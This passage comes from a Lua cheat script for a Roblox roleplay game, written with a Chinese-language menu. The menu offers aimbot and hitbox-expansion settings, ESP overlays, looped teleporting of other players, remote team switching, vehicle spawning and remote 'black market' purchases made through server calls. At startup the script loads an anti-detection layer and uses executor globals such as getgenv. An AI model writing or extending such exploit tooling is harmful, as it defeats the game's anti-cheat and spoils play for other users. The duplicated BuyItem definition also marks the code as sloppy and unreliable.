	Tab:Toggle({ Title = "仅平民", Flag = "aimciv", Callback = function(v) AimConfig.onlyCivilian = v end })
	Tab:Space()
	Tab:Toggle({ Title = "仅战斗中", Flag = "aimcombat", Callback = function(v) AimConfig.combatCheck = v end })

	Tab:Space()
	Tab:Section({ Title = "显示", TextSize = 14 })
	Tab:Toggle({ Title = "FOV 圈", Flag = "aimshowfov", Callback = function(v) AimConfig.showFov = v end })
	Tab:Space()
	Tab:Slider({ Title = "圈线宽", Flag = "aimfovthick", Step = 1,
		Value = { Min = 1, Max = 8, Default = AimConfig.fovThickness },
		Callback = function(v) AimConfig.fovThickness = v end })
	Tab:Space()
	Tab:Toggle({ Title = "准心", Flag = "aimcross", Callback = function(v) AimConfig.showCrosshair = v end })
	Tab:Space()
	Tab:Toggle({ Title = "追踪线", Flag = "aimtracer", Callback = function(v) AimConfig.showTracer = v end })
	Tab:Space()
	Tab:Colorpicker({ Title = "显示颜色", Flag = "aimcolor", Default = nameToColor(AimConfig.color),
		Callback = function(c) AimConfig.color = colorToName(c) end })
end


-- ============================================================
--  Hitbox
-- ============================================================
do
	local Tab = CombatSection:Tab({ Title = "Hitbox", Icon = "solar:scan-bold", IconColor = Blue, IconShape = "Square" })

	Tab:Toggle({ Title = "启用 Hitbox", Flag = "hb",
		Callback = onOff("Hitbox", function(v) HitboxConfig.active = v end) })
	Tab:Space()
	Tab:Slider({ Title = "尺寸", Flag = "hbsize", Step = 1,
		Value = { Min = 2, Max = 40, Default = HitboxConfig.size },
		Callback = function(v) HitboxConfig.size = v end })
	Tab:Space()
	Tab:Slider({ Title = "透明度", Flag = "hbtrans", Step = 0.05,
		Value = { Min = 0, Max = 1, Default = HitboxConfig.transparency },
		Callback = function(v) HitboxConfig.transparency = v end })
	Tab:Space()
	Tab:Dropdown({ Title = "材质", Flag = "hbmaterial",
		Values = { "Neon", "ForceField", "SmoothPlastic", "Glass" }, Value = HitboxConfig.material,
		Callback = function(v) HitboxConfig.material = v end })
	Tab:Space()
	Tab:Colorpicker({ Title = "颜色", Flag = "hbcolor", Default = nameToColor(HitboxConfig.color),
		Callback = function(c) HitboxConfig.color = colorToName(c) end })
	Tab:Space()
	Tab:Toggle({ Title = "彩虹色", Flag = "hbrgb", Callback = function(v) HitboxConfig.rainbow = v end })
	Tab:Space()
	Tab:Toggle({ Title = "脉动", Flag = "hbpulse", Callback = function(v) HitboxConfig.pulse = v end })
	Tab:Space()
	Tab:Toggle({ Title = "轮廓", Flag = "hboutline", Callback = function(v) HitboxConfig.outline = v end })
	Tab:Space()
	Tab:Toggle({ Title = "发光", Flag = "hbglow", Callback = function(v) HitboxConfig.glow = v end })
	Tab:Space()
	Tab:Toggle({ Title = "保留碰撞", Flag = "hbcol", Callback = function(v) HitboxConfig.collision = v end })
	Tab:Space()
	Tab:Toggle({ Title = "算尸体", Flag = "hbcorpse", Callback = function(v) HitboxConfig.checkCorpses = v end })
	Tab:Space()
	Tab:Toggle({ Title = "影响 NPC", Flag = "hbnpc", Callback = function(v) HitboxConfig.affectNPC = v end })
	Tab:Space()
	Tab:Toggle({ Title = "队伍检查", Flag = "hbteam", Callback = function(v) HitboxConfig.teamCheck = v end })
end


-- ============================================================
--  视觉 ESP
-- ============================================================
do
	local Tab = VisualSection:Tab({ Title = "透视 ESP", Icon = "solar:eye-bold", IconColor = Purple, IconShape = "Square" })

	Tab:Toggle({ Title = "启用 ESP", Flag = "esp",
		Callback = onOff("ESP", function(v) ESP.enabled = v end) })
	Tab:Space()
	Tab:Toggle({ Title = "名字", Flag = "espname", Callback = function(v) ESP.name = v end })
	Tab:Space()
	Tab:Toggle({ Title = "距离", Flag = "espdist", Callback = function(v) ESP.distance = v end })
	Tab:Space()
	Tab:Toggle({ Title = "血量", Flag = "esphp", Callback = function(v) ESP.health = v end })
	Tab:Space()
	Tab:Toggle({ Title = "高亮", Flag = "esphl", Callback = function(v) ESP.highlight = v end })
	Tab:Space()
	Tab:Toggle({ Title = "追踪线", Flag = "esptracer", Callback = function(v) ESP.tracer = v end })
	Tab:Space()
	Tab:Dropdown({ Title = "线起点", Flag = "esporigin",
		Values = { "屏幕底部", "屏幕中心" }, Value = ESP.tracerOrigin,
		Callback = function(v) ESP.tracerOrigin = v end })
	Tab:Space()
	Tab:Toggle({ Title = "逃犯强制红", Flag = "espfug", Callback = function(v) ESP.showFugitive = v end })

	Tab:Space()
	Tab:Section({ Title = "显示职业", TextSize = 14 })
	local teamOrder = { "Civilian", "Police", "Prisoner", "Fire", "Medical", "Chef", "Farmer", "Delivery", "Transit", "Road Service" }
	for _, key in ipairs(teamOrder) do
		local cn = TeamNames[key] or key
		Tab:Toggle({ Title = cn, Flag = "esp_" .. key, Default = true,
			Callback = function(v) ESP.selectedTeams[key] = v end })
	end
end



-- ============================================================
--  医疗护送
-- ============================================================
do
	local Tab = OtherSection:Tab({ Title = "医疗护送", Icon = "solar:medkit-bold", IconColor = Red, IconShape = "Square" })

	Tab:Section({ Title = "治疗", TextSize = 14 })
	Tab:Toggle({ Title = "自动治疗", Flag = "medheal",
		Callback = onOff("自动治疗", function(v) MedicalConfig.Heal = v end) })
	Tab:Space()
	Tab:Slider({ Title = "治疗范围", Flag = "medhealrange", Step = 5,
		Value = { Min = 10, Max = 100, Default = MedicalConfig.HealRadius },
		Callback = function(v) MedicalConfig.HealRadius = v end })
	Tab:Space()
	Tab:Button({ Title = "修复MT急救包", Icon = "medkit", Justify = "Center",
		Callback = repairMedkit })

	Tab:Space()
	Tab:Section({ Title = "护送", TextSize = 14 })
	Tab:Toggle({ Title = "自动点护送", Flag = "medescort",
		Callback = onOff("自动点护送", function(v) MedicalConfig.Escort = v end) })

	Tab:Space()
	Tab:Section({ Title = "循环传送", TextSize = 14 })
	Tab:Toggle({ Title = "循环传送血量低于100的玩家", Flag = "medlooplow",
		Callback = onOff("循环传送残血", function(v) MedicalConfig.LoopLow = v end) })
	Tab:Space()
	Tab:Toggle({ Title = "循环传送血量0的玩家", Flag = "medloopdead",
		Callback = onOff("循环传送倒地", function(v) MedicalConfig.LoopDead = v end) })
	Tab:Space()
	Tab:Toggle({ Title = "不传送警察队伍", Flag = "medskipcop",
		Callback = function(v) MedicalConfig.SkipPolice = v end })
	Tab:Space()
	Tab:Toggle({ Title = "不传送平民队伍", Flag = "medskipciv",
		Callback = function(v) MedicalConfig.SkipCivilian = v end })
	Tab:Space()
	Tab:Toggle({ Title = "只传送附近的玩家", Flag = "mednearonly",
		Callback = function(v) MedicalConfig.NearOnly = v end })
	Tab:Space()
	Tab:Slider({ Title = "附近距离", Flag = "medneardist", Step = 5,
		Value = { Min = 10, Max = 100, Default = MedicalConfig.NearDist },
		Callback = function(v) MedicalConfig.NearDist = v end })
end


-- ============================================================
--  地图传送 / 换队 / 车辆
-- ============================================================
do
	local Tab = OtherSection:Tab({ Title = "传送与队伍", Icon = "solar:location-bold", IconColor = Green, IconShape = "Square" })

	Tab:Section({ Title = "地图传送", TextSize = 14 })
	local locationName = LocationNames[1]
	Tab:Dropdown({ Title = "选择地点", Flag = "locpick",
		Values = LocationNames, Value = LocationNames[1],
		Callback = function(v) locationName = v end })
	Tab:Space()
	Tab:Button({ Title = "传送到选定地点", Icon = "location-arrow", Justify = "Center",
		Callback = function()
			local point = LocationTable[locationName]
			if point then
				teleportToPoint(point)
				Notify("地图传送", "已传送到" .. locationName, "location-arrow")
			end
		end })

	Tab:Space()
	local quickMap = {
		{ "监狱广场", "固定｜监狱广场" },
		{ "海滩桥下消星点", "固定｜圣奥里海滩桥下(消星点)" },
		{ "瀑布洞穴消星点", "固定｜瀑布洞穴(消星点)" },
		{ "地图右下消星点", "固定｜地图右下(消星点)" },
		{ "警察局", "队伍点｜警察局" },
		{ "医院", "队伍点｜医院" },
		{ "大银行", "银行｜大银行" },
		{ "圣奥里服装店", "固定｜圣奥里服装店" },
	}
	for _, q in ipairs(quickMap) do
		Tab:Button({ Title = q[1], Icon = "location-arrow", Justify = "Center",
			Callback = function()
				local point = LocationTable[q[2]]
				if point then
					teleportToPoint(point)
					Notify("地图传送", "已传送到" .. q[1], "location-arrow")
				end
			end })
		Tab:Space()
	end

	Tab:Section({ Title = "远程换队", TextSize = 14 })
	local teamName = "警察"
	Tab:Dropdown({ Title = "选择队伍", Flag = "teampick",
		Values = { "警察", "医生", "消防", "转运", "配送", "道路服务" }, Value = "警察",
		Callback = function(v) teamName = v end })
	Tab:Space()
	Tab:Button({ Title = "更换指定队伍", Icon = "users", Justify = "Center",
		Callback = function()
			switchTeam(teamName)
			Notify("换队", "已尝试换到" .. teamName .. "，没成功就再点一次", "users")
		end })
	Tab:Space()
	Tab:Button({ Title = "退出当前队伍", Icon = "sign-out-alt", Justify = "Center",
		Callback = function()
			leaveTeam()
			Notify("退队", "已请求退出队伍", "sign-out-alt")
		end })

	Tab:Space()
	Tab:Section({ Title = "车辆", TextSize = 14 })
	Tab:Button({ Title = "生成林肯 LS 2002", Icon = "car", Justify = "Center",
		Callback = spawnLincoln })
end


-- ============================================================
--  设置 / 关于
-- ============================================================
do
	local Tab = OtherSection:Tab({ Title = "设置", Icon = "solar:settings-bold", IconColor = Grey, IconShape = "Square" })

	Tab:Section({ Title = "配置", TextSize = 14 })
	local ConfigManager = Window.ConfigManager
	local ConfigName = "default"

	Tab:Input({ Title = "配置名", Flag = "cfgname", Value = "default", Icon = "file-cog",
		Callback = function(v) ConfigName = v end })
	Tab:Space()

	local AllConfigsDropdown = Tab:Dropdown({ Title = "已有配置", Flag = "cfgsel",
		Values = ConfigManager:AllConfigs(), Value = nil,
		Callback = function(v) ConfigName = v end })
	Tab:Space()

	Tab:Button({ Title = "保存配置", Icon = "download", Justify = "Center", Callback = function()
		Window.CurrentConfig = ConfigManager:Config(ConfigName)
		if Window.CurrentConfig:Save() then
			Notify("配置", "'" .. ConfigName .. "' 已保存", "check")
		end
		AllConfigsDropdown:Refresh(ConfigManager:AllConfigs())
	end })
	Tab:Space()
	Tab:Button({ Title = "读取配置", Icon = "refresh-cw", Justify = "Center", Callback = function()
		Window.CurrentConfig = ConfigManager:CreateConfig(ConfigName)
		if Window.CurrentConfig:Load() then
			Notify("配置", "'" .. ConfigName .. "' 已读取", "refresh-cw")
		end
	end })

	Tab:Space()
	Tab:Section({ Title = "窗口", TextSize = 14 })
	Tab:Keybind({ Flag = "uibind", Title = "开关菜单按键",
		Callback = function()
			if UI.WindowMinimized then
				pcall(function() Window:Open() end)
				UI.WindowMinimized = false
			else
				pcall(function() Window:Close() end)
				UI.WindowMinimized = true
			end
		end })
	Tab:Space()
	Tab:Button({ Title = "收起窗口（右键任意位置可重新呼出菜单）", Icon = "minimize-2", Justify = "Center",
		Callback = function()
			pcall(function() Window:Close() end)
			UI.WindowMinimized = true
		end })
	Tab:Space()
	Tab:Button({ Title = "销毁窗口", Icon = "trash", Justify = "Center", Color = Color3.fromHex("#ff4830"),
		Callback = function() Window:Destroy() end })

	Tab:Space()
	Tab:Section({ Title = "说明", TextSize = 14 })
	Tab:Paragraph({
		Title = "BCNK · WindUI",
		ImageSize = 0,
	})
end
-- ============================================================
-- 黑市远程商店 (追加模块)
-- ============================================================
local ShopTab = Window:Tab({ Title = "黑市商店", Icon = "shopping-cart" })

local function BuyItem(path, itemName)
	local stuff = ReplicatedStorage:FindFirstChild("Stuff")
	if not stuff then return false end
	for _, part in ipairs(string.split(path, "/")) do
		stuff = stuff:FindFirstChild(part)
		if not stuff then return false end
	end
	local item = stuff:FindFirstChild(itemName)
	if not item then return false end
	return PlayerFunc:InvokeServer("purchase", { isRestaurant = false, item = item, quantity = 1, color = nil }) == true
end
local function BuyItem(path, itemName)
	local stuff = ReplicatedStorage:FindFirstChild("Stuff")
	if not stuff then return false end
	for _, part in ipairs(string.split(path, "/")) do
		stuff = stuff:FindFirstChild(part)
		if not stuff then return false end
	end
	local item = stuff:FindFirstChild(itemName)
	if not item then return false end
	return PlayerFunc:InvokeServer("purchase", { isRestaurant = false, item = item, quantity = 1, color = nil }) == true
end
ShopTab:Paragraph({ 
    Title = "商店", 
    Desc = "远程购买黑市物品。", 
    Image = "shopping-bag", 
    ImageSize = 32 
})

local StoreItems = {
    {"解密电路", "Black Market/1", "Decryption Circuit"},
    {"绿色USB", "Black Market/5", "Green USB"},
    {"喷漆", "Black Market/8", "Crew Graffiti"},
    {"C4", "Black Market/4", "C4"},
    {"入侵工具", "Black Market/3", "Hacking Tool"},
    {"撬锁工具", "Black Market/2", "Lockpick Device"}
}

for _, data in ipairs(StoreItems) do
    ShopTab:Button({
        Title = "购买: " .. data[1],
        Icon = "coin",
        Callback = function()
            local success = BuyItem(data[2], data[3])
            WindUI:Notify({ 
                Title = "黑市商店", 
                Content = success and ("成功购买 " .. data[1]) or "购买失败 (钱不够或物品未解锁)", 
                Icon = success and "check" or "x", 
                Duration = 3 
            })
        end
    })
end
Window:SelectTab(1)

UI.Window = Window
UI.WindUI = WindUI


	return UI
end

-- ===========================================================================
--  四、启动
-- ===========================================================================
-- e 的功能函数里有两处直接调全局 Notify（e 里它是菜单段才 local 的），
-- 这里补一个全局兜底，保证这两条提示正常弹出
Notify = function(title, desc)
	pcall(IslandAPI.Notify, tostring(title or "BCNK"), tostring(desc or ""))
end
IslandAPI.SetQuiet(true)
IslandAPI.ShowLoader()
IslandAPI.StartAutoLoad(4.2)
IslandAPI.SetStatus("正在装配面板...")

task.spawn(function()
	local okAD, State = pcall(RunAntiDetect)
	if not okAD then
		warn("[BCNK] 过检测层加载失败：" .. tostring(State))
		State = {}
	end

	local ok, err = pcall(RunFeatures, State, IslandAPI.WindUI)
	IslandAPI.SetQuiet(false)
	IslandAPI.FlushNav()
	if #IslandAPI.pages > 0 then
		IslandAPI.SelectPage(1)
	end
	if ok then
		IslandAPI.SetStatus("已就绪 · 点顶部胶囊打开面板")
		IslandAPI.Notify("BCNK", "功能已就绪，点胶囊打开面板", 2.6)
	else
		warn("[BCNK] 功能加载失败：" .. tostring(err))
		IslandAPI.SetStatus("加载出错：" .. tostring(err))
		IslandAPI.Notify("BCNK", "加载出错：" .. tostring(err), 5)
	end
	IslandAPI.FeaturesReady()
end)

pcall(function()
	local env = getgenv and getgenv()
	if env then env.DynamicIsland = IslandAPI end
end)

return IslandAPI
